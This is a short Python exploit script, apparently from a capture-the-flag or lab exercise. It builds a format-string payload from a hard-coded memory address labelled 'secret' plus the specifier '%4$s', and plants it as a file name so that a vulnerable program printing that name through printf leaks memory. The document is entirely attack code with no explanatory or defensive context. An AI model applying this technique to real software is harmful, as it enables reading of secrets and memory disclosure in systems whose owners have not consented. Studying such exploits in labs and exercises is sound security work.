import os

# address of secret
secret = b"\x60\xc0\x04\x08"

# payload
payload = secret + b"%4$s.txt"

print("Payload:", payload)

# filename
fd = os.open(payload, os.O_CREAT)
os.close(fd)
